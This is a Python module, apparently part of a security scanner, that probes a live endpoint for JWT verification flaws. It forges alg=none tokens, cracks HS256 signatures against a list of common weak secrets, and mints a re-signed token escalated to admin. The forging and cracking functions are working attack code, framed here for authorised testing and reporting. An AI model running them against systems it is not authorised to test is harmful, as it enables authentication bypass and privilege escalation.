"""JWT tampering probe for live targets.

Given a valid bearer JWT (the operator's test token) and a protected
endpoint, this checks the two classic verification failures:

* **alg=none**: re-encode the header as ``{"alg":"none"}`` with an empty
  signature. If the server still returns the authenticated response, it is
  not verifying the signature at all (CWE-347).
* **Weak signing key**: re-sign the (optionally privilege-escalated) payload
  with HS256 using a short built-in list of common secrets. A match means
  the key is brute-forceable (CWE-326/798).

A finding requires a *control*: the endpoint must return 200 with the real
token and a non-200 (or a materially different body) with a junk token, so a
permissive endpoint is never mistaken for a broken verifier.

No third-party JWT library is used — only HMAC from the stdlib — so the probe
has no new dependency.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
from typing import Any
from urllib.parse import urljoin, urlparse

import httpx

from services.target_guard import validate_target_url

logger = logging.getLogger(__name__)

# Small, well-known HS256 secrets (Juice Shop, tutorials, common defaults).
_WEAK_KEYS = (
    "secret", "secretkey", "secret_key", "password", "changeme", "jwt_secret",
    "your-256-bit-secret", "supersecret", "admin", "key", "test", "dev",
    "node", "express", "token", "mysecret", "topsecret", "qwerty", "123456",
)


def _b64url_decode(part: str) -> bytes:
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _encode(header: dict, payload: dict, signature: bytes = b"") -> str:
    seg = f"{_b64url(json.dumps(header, separators=(',', ':')).encode())}." \
          f"{_b64url(json.dumps(payload, separators=(',', ':')).encode())}"
    return f"{seg}.{_b64url(signature)}"


def decode_jwt(token: str) -> tuple[dict, dict] | None:
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        return json.loads(_b64url_decode(parts[0])), json.loads(_b64url_decode(parts[1]))
    except (ValueError, json.JSONDecodeError):
        return None


def forge_alg_none(token: str) -> str | None:
    decoded = decode_jwt(token)
    if not decoded:
        return None
    header, payload = decoded
    for variant in ("none", "None", "NONE"):
        header = {**header, "alg": variant}
    return _encode({**header, "alg": "none"}, payload, b"")


def crack_hs256(token: str, keys: tuple[str, ...] = _WEAK_KEYS) -> str | None:
    """Return the first secret that validates the token's HS256 signature."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    header = decode_jwt(token)
    if not header or header[0].get("alg", "").upper() != "HS256":
        return None
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    try:
        want = _b64url_decode(parts[2])
    except ValueError:
        return None
    for key in keys:
        got = hmac.new(key.encode(), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(got, want):
            return key
    return None


def forge_hs256(token: str, key: str, escalate: dict | None = None) -> str | None:
    decoded = decode_jwt(token)
    if not decoded:
        return None
    header, payload = decoded
    payload = {**payload, **(escalate or {})}
    header = {**header, "alg": "HS256"}
    sig = hmac.new(key.encode(), f"{_b64url(json.dumps(header, separators=(',', ':')).encode())}."
                   f"{_b64url(json.dumps(payload, separators=(',', ':')).encode())}".encode(),
                   hashlib.sha256).digest()
    return _encode(header, payload, sig)


def _finding(url: str, kind: str, cwe: str, detail: str, evidence: str) -> dict[str, Any]:
    return {
        "title": f"JWT {kind}",
        "severity": "high",
        "category": "DAST",
        "type": f"JWT {kind}",
        "owasp_category": "A02:2021 - Cryptographic Failures",
        "cwe": cwe,
        "description": detail,
        "evidence": evidence[:200],
        "file_path": urlparse(url).path or "/",
        "url": url,
        "method": "GET",
        "line_start": 1,
        "line_end": 1,
        "detected_by": "JwtProbe",
        "runtime_verified": True,
    }


def _token_of(profile: dict[str, Any] | None) -> str | None:
    token = str((profile or {}).get("bearer_token") or "")
    return token if token.count(".") == 2 else None


class JwtProbe:
    def __init__(self, *, allow_private: bool = False, timeout_s: float = 10.0) -> None:
        self.allow_private = allow_private
        self.timeout_s = timeout_s

    async def probe(
        self,
        base_url: str,
        *,
        protected_paths: list[str],
        primary_auth: dict[str, Any] | None = None,
        http_client: httpx.AsyncClient | None = None,
    ) -> list[dict[str, Any]]:
        verified = validate_target_url(base_url, allow_private=self.allow_private)
        token = _token_of(primary_auth)
        if not token or not protected_paths:
            return []
        owns = http_client is None
        client = http_client or httpx.AsyncClient(timeout=self.timeout_s, follow_redirects=False)
        try:
            target = await self._pick_controlled_endpoint(client, verified, protected_paths, token)
            if not target:
                logger.info("JwtProbe: no endpoint that authenticates with the token and rejects junk; skipping")
                return []
            return await self._run_checks(client, target, token)
        finally:
            if owns:
                await client.aclose()

    async def _req(self, client, url, token):
        headers = {"Authorization": f"Bearer {token}"} if token is not None else {}
        try:
            return await client.get(url, headers=headers)
        except Exception as exc:  # noqa: BLE001
            logger.debug("JwtProbe request failed for %s: %s", url, exc)
            return None

    async def _pick_controlled_endpoint(self, client, base, paths, token):
        """Find a path that requires auth: real token -> 200, no token -> not 200.

        The negative control is *no* Authorization header (endpoint requires a
        token), not a bad-signature token — a server that skips signature
        verification would accept the latter, which is exactly what we are
        trying to detect, so it must not gate the probe out.
        """
        for raw in paths:
            url = urljoin(base.rstrip("/") + "/", raw.lstrip("/"))
            good = await self._req(client, url, token)
            none = await self._req(client, url, None)
            if good is not None and none is not None and good.status_code == 200 \
                    and none.status_code != 200 and len(good.text.strip()) > 2:
                return {"url": url, "good_status": good.status_code, "good_body": good.text}
        return None

    async def _run_checks(self, client, target, token):
        url = target["url"]
        out: list[dict[str, Any]] = []

        forged_none = forge_alg_none(token)
        if forged_none:
            resp = await self._req(client, url, forged_none)
            if resp is not None and resp.status_code == 200 and len(resp.text.strip()) > 2:
                out.append(_finding(
                    url, "Signature Not Verified (alg=none)", "CWE-347",
                    f"A token with header alg=none and an empty signature was accepted (HTTP 200) at {url}; "
                    "the server does not verify JWT signatures.",
                    "alg=none accepted"))

        key = crack_hs256(token)
        if key:
            forged = forge_hs256(token, key, escalate={"role": "admin", "isAdmin": True})
            resp = await self._req(client, url, forged) if forged else None
            accepted = resp is not None and resp.status_code == 200
            out.append(_finding(
                url, "Weak Signing Key", "CWE-326",
                f"The JWT HS256 signature is signed with a brute-forceable secret ('{key}'); an attacker can "
                f"mint arbitrary tokens. A re-signed admin token was {'accepted' if accepted else 'minted'} "
                f"against {url}.",
                f"HS256 key='{key}'"))
        return out
